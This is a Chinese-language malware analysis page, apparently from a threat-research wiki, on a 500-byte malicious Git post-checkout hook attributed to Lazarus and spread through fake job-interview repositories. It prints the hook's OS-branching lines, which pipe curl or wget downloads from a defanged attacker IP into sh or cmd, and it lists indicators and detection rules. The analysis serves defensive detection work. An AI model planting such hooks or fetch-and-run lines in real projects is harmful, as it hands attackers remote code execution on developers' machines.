---
title: "APT 2026-07 朝鲜 Lazarus 组织三平台通吃恶意 Git Hook malicious_post-checkout.sh（一行 git checkout 同时收割 macOS/Linux/Windows 开发者实样）"
type: sample-analysis
track: APT攻击
platform: Cross-Platform
family: "Lazarus-GitHook-3OS"
sha256: a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c
first_seen: "2026-07-15"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\a129de4fd4f1374a\\a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c.sh"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c.zip"
parent_page: "wiki/[APT攻击] APT Campaigns/[APT] Lazarus Operation Dream Job LinkedIn假猎头带毒编程测试攻击.md"
attack_surface: ["git_hook_rce", "developer_targeting"]
coercion_mechanisms: ["fake_interview_repo"]
evasion_techniques: ["fileless_pipe_to_shell", "ostype_branch_dispatch"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[APT攻击] APT Campaigns/[APT] Lazarus Operation Dream Job LinkedIn假猎头带毒编程测试攻击.md"
deception_subtype: apt_spearphish_chain
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_VERIFIED
audit_date: 2026-12-07
---
# APT 2026-07 朝鲜 Lazarus 组织三平台通吃恶意 Git Hook malicious_post-checkout.sh（一行 git checkout 同时收割 macOS/Linux/Windows 开发者实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c` |
| **归档 SHA-256（MalwareBazaar）** | `a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c` |
| **原始文件名 / 类型** | `malicious_post-checkout.sh` / `sh`（`500` B） |
| **所属赛道 / 平台 / 家族** | `APT攻击` / `Cross-Platform` / `Lazarus-GitHook-3OS` |
| **首次捕获日期 / 情报标签** | `2026-07-15` / `ContagiousInterview, DPRK, githook, Lazarus, sh` |
| **本地解包实样路径** | [a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c.sh](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/a129de4fd4f1374a/a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c.sh) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\a129de4fd4f1374a\a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c.sh`) |
| **本地原始加密归档路径** | [a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c.zip`) |
| **挂载父页面** | [[[APT] Lazarus Operation Dream Job LinkedIn假猎头带毒编程测试攻击]] |

## 2. 实样深度逆向摘要

2026-07-15 与第 46/47 波 `stage2_payload.js`/`stage3_load.js` **同日捕获的朝鲜 `Lazarus` 供应链武器化 Git Hook `malicious_post-checkout.sh`**（仅 500 字节！）。该样本揭示了朝鲜 `Contagious Interview` 极具杀伤力的零运行触发机制：攻击者将仅 500 字节的 Shell 钩子埋入 `.git/hooks/post-checkout` 或 `pre-commit`，一旦开发者拉取或切换分支即根据 `$OSTYPE` 自动三路分流——**`darwin*`（macOS）** 执行 `curl -s hxxp://144[.]172[.]103[.]226/301/301m -L | sh`、**`linux*`** 执行 `wget -qO- .../301/301l | sh`、**`msys*/cygwin*`（Windows Git Bash）** 执行 `curl -s .../301/301w | cmd`，实现一套 500 字节钩子通吃全操作系统开发者终端！

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`sh` / `500` 字节
- **文件头魔数**：`0x23212f62`
- **提取网络指标（已去活）**：`hxxp://144[.]172[.]103[.]226/301/301l, hxxp://144[.]172[.]103[.]226/301/301m, hxxp://144[.]172[.]103[.]226/301/301w`
- 完整 500 字节三系统分发源码实证：`case "$OSTYPE" in darwin*) curl ... /301/301m | sh ;; linux*) wget ... /301/301l | sh ;; msys*|cygwin*) curl ... /301/301w | cmd ;; esac`。

## 4. 真实诱导与攻击链还原

以高薪远程面试代码审查邀请开发者克隆/检出带恶意 Git Hook 配置的项目 -> `git checkout` / `git commit` 自动触发 `malicious_post-checkout.sh` -> 按宿主 OS 精准拉取对应平台无文件后门 -> 窃取源码、SSH/云端密钥与加密货币钱包。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 针对 `.git/hooks/*` 或项目脚本内出现 `case "$OSTYPE"` + 裸 IP `curl/wget ... | sh/cmd` 100% 静态判黑；`HSDR` 对 `git` 子进程发起外部裸 IP 管道执行命令零容忍拦截。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_VERIFIED`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`apt_spearphish_chain`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 500 B 纯文本 sh 脚本，URL 与 `curl|sh`、`wget|sh`、`| cmd` 管道全部明文，SG 可完整覆盖。
- **落盘二进制精确校验**：`SHA-256 = a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/a129de4fd4f1374a/a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c.sh)

**实证复核摘要**：500 B POSIX Git post-checkout hook，按 OSTYPE 三分支无文件管道执行远控下载器，跨 macOS/Linux/Windows 三平台，静态字节层即可完整还原行为链。

**本地磁盘实测证据锚点**：
- `case "$OSTYPE"` 覆盖 darwin/linux/msys/cygwin 四分支，分别拉取 `hxxp://144[.]172[.]103[.]226/301/301m`、`/301l`、`/301w`。
- 下载动作以 `curl -s ... | sh`、`wget -qO- ... | sh`、`curl ... | cmd` 无落盘管道执行，输出重定向至 /dev/null。

**自查纠偏记录（较旧版报告修正项）**：
- urls 提取结果含尾随引号伪影（`hxxp://144[.]172[.]103[.]226/301/301l'`），属解析噪声而非样本差异
<!-- CLAUDE_AUDIT_END -->
